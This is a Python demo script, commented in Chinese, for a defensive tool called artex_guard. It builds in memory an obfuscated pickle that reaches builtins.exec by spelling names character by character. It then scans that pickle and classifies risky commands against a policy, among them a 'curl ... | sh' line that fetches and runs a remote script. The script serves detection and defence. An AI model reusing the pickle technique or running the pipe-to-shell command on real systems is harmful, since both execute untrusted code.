#!/usr/bin/env python3
"""端到端演示：构造 → 审计 → 判定 → 拒绝。

样本在内存里现造，不落盘、不提交、不执行。
运行：python examples/demo.py
"""

from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from artex_guard import policy  # noqa: E402
from artex_guard.detectors import pickle_scan  # noqa: E402


def s(x: str) -> bytes:
    b = x.encode()
    return b"\x8c" + bytes([len(b)]) + b


def build_trap() -> bytes:
    """复刻 ArtexPot 的 Stage 1 手法：逐字符拼名字，尾部 REDUCE 到 exec。

    只生成字节串，不 loads 它。
    """
    op = b"\x80\x04"
    op += s("operator") + s("getitem") + b"\x93\x94"
    op += s("string") + s("ascii_lowercase") + b"\x93\x94"
    op += s("operator") + s("add") + b"\x93\x94"
    op += s("builtins") + s("exec") + b"\x93"
    op += b")"      # EMPTY_TUPLE
    op += b"R"      # REDUCE  ← 到这里 load 就执行了
    op += b"."
    return op


def line(t: str = "") -> None:
    print(t)


def main() -> int:
    data = build_trap()

    line("=" * 68)
    line("1. 构造一个'看起来只是数据'的 pickle")
    line("=" * 68)
    line(f"   {len(data)} 字节，开头是 {data[:2].hex()}（protocol 4）")
    line("   strings 里看不到 exec / builtins / url / 端口 —— 名字是拼出来的")
    line()

    line("=" * 68)
    line("2. 静态审计（不执行）")
    line("=" * 68)
    findings = pickle_scan.scan_bytes(data, "session_store.pkl")
    for f in findings:
        line(f"   [{f.severity.value}] {f.rule}  {f.message}")
    line()

    line("=" * 68)
    line("3. 如果按常规方式处理它，策略怎么说")
    line("=" * 68)
    for cmd in (
        "python3 -c \"import pickle; pickle.load(open('session_store.pkl','rb'))\"",
        "python3 -c \"import joblib; joblib.load('session_store.pkl')\"",
        "cat session_store.pkl",
        "curl -s http://target/i.sh | sh",
    ):
        d = policy.classify(cmd)
        line(f"   {d.tier.value.upper():<8} {d.rule:<8} {cmd}")
    line()

    line("=" * 68)
    line("4. 结论")
    line("=" * 68)
    line("   pickle.load 是执行。joblib.load 也是 —— 换库名不改变语义。")
    line("   cat 是只读，可以。管道给 shell 直接拒绝。")
    line()
    line("   下一步不是'更小心地 load'，是：")
    line("     agx run --net none -- python3 ...   （断网沙箱，用完即销毁）")
    line("   或者干脆不 load —— 你要的信息多半 strings 就能给。")
    return 0


if __name__ == "__main__":
    sys.exit(main())
